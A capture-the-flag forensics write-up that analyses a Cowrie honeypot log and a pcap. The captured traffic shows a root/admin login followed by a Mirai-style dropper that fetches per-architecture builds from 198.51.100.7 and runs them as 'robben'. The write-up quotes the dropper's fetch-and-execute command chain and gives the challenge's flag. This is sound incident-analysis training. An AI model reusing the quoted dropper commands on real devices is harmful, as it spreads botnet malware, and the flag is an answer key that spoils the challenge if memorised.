---
title: "Phantom"
ctf: "RxR CTF"
date: 2026-11-27
category: dfir
difficulty: easy
points: 100
flag_format: "RxR{...}"
author: "Buffy"
---

# Phantom

A Cowrie SSH honeypot log plus a pcap. A successful root login, then a Mirai-style dropper that pulls architecture-specific payloads, renames them to `robben`, and runs them.

## Reading the Cowrie events

```bash
unzip -q Phantom.zip -d /tmp/phantom
python3 - <<'PY'
import json
for line in open('/tmp/phantom/Phantom/cowrie.json'):
    e=json.loads(line)
    if e.get('eventid') in ('cowrie.login.success','cowrie.command.input','cowrie.session.file_download'):
        print(e.get('eventid'), e.get('password'), e.get('url'), e.get('destfile'))
        if e.get('eventid')=='cowrie.command.input': print(e['input'])
PY
```

- `cowrie.login.success`: user `root`, password `admin`, sensor `edge-gw-03`.
- Command downloads from `http://198.51.100.7/...`.
- Download event shows `destfile: /robben` ("Saved redir contents..." to robben).

## Counting the builds

I pulled the build names straight out of the pcap:

```bash
strings /tmp/phantom/Phantom/capture.pcap | grep -oE '/bins/phantom\.[a-z0-9]+' | sort -u
```

Builds: `phantom.arm4, arm5, arm6, arm7, m68k, mips, mpsl, ppc, sh4, x86` = **10** different builds.

Each command pattern: fetch `phantom.<arch>`, `cat phantom.<arch> >robben; chmod +x *; ./robben Payload`.

## Flag

```
RxR{admin_198.51.100.7_robben_10}
```

## What I took from it

- The dropper uses wget/curl/tftp/ftpget across multiple architectures; the renamed execution name `robben` is consistent in the pcap commands and the Cowrie `destfile`.
- The commands in the log are malicious — I did all of this statically on the provided artifacts only.
